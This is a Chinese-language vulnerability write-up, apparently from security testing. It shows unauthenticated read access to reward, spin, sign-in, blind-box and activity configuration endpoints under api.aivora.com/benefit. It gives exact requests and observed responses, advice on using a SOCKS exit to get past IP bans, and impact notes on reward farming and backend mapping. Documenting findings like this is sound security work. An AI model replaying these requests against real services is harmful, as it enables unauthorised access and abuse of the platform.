# Aivora 裸 /benefit 前缀整族运营/发奖配置 handler 无鉴权（匿名只读）

## 结论

`api.aivora.com` 的 `/benefit` 独立 upstream（**不经 partner 42B 网关**）里，有一整族 handler **自身没有挂登录门**：

- 不需要 Cookie / Token / Authorization / exchange-token；
- 连 `/benefit` 常见的自报 `Exchange-User` 头也不需要（这一点区别于 KB `aivora-benefit-exchange-user-header-login-gate-bypass-idor`）；
- 只需 `Origin` / `Referer` / `Exchange-Language` / `Exchange-Device-Type` / `Exchange-Client` / `Exchange-Device-Id` 这类客户端标识头，即返回 `200 + code="0"` 的真实运营/发奖配置。

同一前缀的其他 handler 门仍在（见阴性对照），所以 `code="0"` 不是统一兜底，而是**逐 handler 漏加鉴权**。

## 前置条件

1. `api.aivora.com:443` 应用层可达（边缘 `Server: CW` = 华为云 CDN）。
2. 零账号、零 Token、零 Cookie、零 Authorization、零签名，不需要 `Exchange-User`。
3. 直连出口常被边缘按客户端 IP 封（openresty `Forbid_code 020100`）→ 需要一条可用 SOCKS 出口；用 `ipify` 之类的回显确认出口一致。
4. 本机有 TUN / fake-IP / 全局代理时必须显式 `-x socks5h://<EXIT>:<PORT>` 或 `--noproxy '*'`，否则拿到的是代理拦截页/CDN 假响应。
5. 逐发 ≥1.8s，只做只读（GET / 空体 POST）。

## 请求头基线

```http
Host: api.aivora.com
Origin: https://www.aivora.com
Referer: https://www.aivora.com/
Exchange-Language: en_US
Exchange-Device-Type: web
Exchange-Client: pc
Exchange-Device-Id: 5f2c9a1b-1111-2222-3333-444455556666
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```

## 复现

### 0) 信道锚点（必做，证明到达应用层且非 CDN 伪造 200）

```http
GET /spot/api/sapi/v1/head HTTP/1.1
Host: api.aivora.com
（上述基线头）
```

实测：`HTTP 200 / 66B / sha16=25cbc230cdee8bea`

```json
{"code":"0","data":true}
```

### 1) 定生死：任务阈值与发奖额

```http
GET /benefit/task/list?pageSize=1 HTTP/1.1
Host: api.aivora.com
Origin: https://www.aivora.com
Referer: https://www.aivora.com/
Exchange-Language: en_US
（无 Cookie / Token / Authorization）
```

实测：`HTTP 200 / 2357B / sha16=b742541edfb192c1`

```json
{"code":"0","data":[{"id":1000039,"taskType":"futures","threshold":"100000","rewardItemType":"LUCK_COIN","rewardAmount":"550"}, ...]}
```

配置里可见阈值 `1000 / 5000 / 30000 / 100000` 与奖励 `160 / 150 / 300 / 550 LUCK_COIN`。

> `pageSize` 未被消费：传 1 仍返全量配置。别据此判"分页失效"。

### 2) 转盘奖励表（按 VIP 等级，含加密币奖励）

```http
GET /benefit/spin/rewardAndTask HTTP/1.1
Host: api.aivora.com
（无 Cookie / Token / Authorization）
```

实测：`HTTP 200 / 8691B / sha16=49be81764fb95026`

```json
{"code":"0","data":[{"vipLevel":0,"spinRewardList":[{"rewardItemType":"CRYPTO_CURRENCY","rewardAmount":"1","symbol":"SOL"}, ...]}, ...]}
```

### 3) 签到阶梯

```http
GET /benefit/benefits/signIn/rewards HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 558B`，7 日签到阶梯奖励 20~80。

### 4) 盲盒门槛

```http
GET /benefit/vipBox/list HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 1423B / sha16=741121c27fa2632b`

```json
{"code":"0","data":[{"boxId":1,"vipLevel":1,"boxThreshold":"4000","showThreshold":"4000"}, ...]}
```

阈值族：`boxThreshold 4000 / 6100`，`showThreshold 4000 ~ 28200`。

### 5) 幸运商店商品

```http
GET /benefit/luckyStore/page HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 258B`，含 `couponValue 10` / `price 1000` / `dayLimit` / `activeRate`。

### 6) 全站累计发放额

```http
GET /benefit/spin/totalReward HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 59B`，累计发放 `690,734.7`。

### 7) 当前活动

```http
GET /benefit/activity/getActivity HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 175B` → `welcome_campaign` / `activityId 1`。

### 8) 活动中心配置（顺带泄露内部后台 OBS 目录）

```http
POST /benefit/ac-center/get-acs HTTP/1.1
Host: api.aivora.com
Content-Type: application/json

{}
```

实测：`HTTP 200 / 668B / sha16=dd0215a88c151523`

```json
{"code":"0","data":{"items":[{"activityType":"virtual_trading_competition","title":"...","acImage":"https://<public-obs-bucket>/operate-web/backstage/..."}]}}
```

`acImage` 指向对象存储里 `operate-web/backstage/` 内部后台目录，泄露后台前端资源组织方式。

## 阴性对照（关键，写报告必带）

同一批、同一出口、同样零凭据：

| 请求 | 响应 | 说明 |
|---|---|---|
| `GET /benefit/benefits/share` | `200 / 72B / sha16=060c879888bde915` `{"code":"10000","msg":"benefit.user_not_login"}` | 同前缀 handler **登录门在位** |
| `GET /benefit/zzq-rand9931` | `404 / 61B / sha16=fb81f11c80dfc1f2` `{"error":"Not Found","message":"Interface does not exist"}` | 未注册路径基线 |
| 上述 8 个配置接口 | `200 / code"0" / 真实配置` | 逐 handler 缺鉴权 |

结论链：**门在位的 handler 会明确报未登录 → 未知路径明确 404 → 因此 `code"0"` 不是统一兜底，而是这些 handler 自身没挂登录门。**

## 判据

| 观测 | 含义 |
|---|---|
| `200` + `code:"0"` + `succ:true` + `data` 为业务结构（非空对象/数组） | 未授权读取成立 |
| 同前缀 `benefits/share` 匿名回 `10000 benefit.user_not_login` | 排除全局兜底 |
| 随机路径回 `404 Interface does not exist` | 证明后续 code0 是真实 handler 返回 |
| `/spot/api/sapi/v1/head` 回 66B `{"code":"0","data":true}` | 信道锚点，排除 CDN 伪造 200 |
| 多个不同业务域（任务/转盘/签到/盲盒/商店/活动）同时 code0 | 属"整族 handler 缺门"，非单点疏漏 |

## 影响

- **运营/发奖参数全透明**：任务门槛、奖励额、转盘各 VIP 等级奖池（含 1 SOL 等加密币）、签到阶梯、盲盒门槛、商店售价与日限、活动排期与累计发放额。
- 可精确测算薅取成本与 ROI、定位资金投放节奏、预判活动上线时间。
- 附带泄露内部后台 OBS 目录结构（`operate-web/backstage/`），为后台面测绘提供入口线索。
- 无需注册/登录，流量与正常 App/Web 请求难以区分。

## 关联条目（不要互相替代）

- KB `aivora-benefit-spin-reward-carousel-unauth-pii-harvest`（1130）：同 `/benefit` upstream，但那条是 `spin/reward/carousel` 的**中奖记录 PII**；本条是**配置/发奖参数**，端点与数据面不同。
- KB `aivora-benefit-exchange-user-header-login-gate-bypass-idor`（1091）：同 upstream，但那条是「登录门只信自报 `Exchange-User` 头」的跨属主 IDOR；**本条不需要任何身份头**，是 handler 级缺门。
- KB `aivora-exchange-llm-trade-v3-api-docs-unauth-openapi`（1128）/ `aivora-llmtrade-*` 系列：同宿主不同业务前缀，属同一"逐 handler 缺门"系统性缺陷族。

## 边界与未验证部分（如实记录）

- 本轮只做只读 GET 与空体 POST，无写入面验证。
- 未对 `task/list` 之外的分页/筛选参数做穷举；`pageSize` 在该接口被忽略。
- 未验证是否存在可进一步影响发奖结果的写 handler（如需继续，只发空体/不存在 id，勿对真实用户操作）。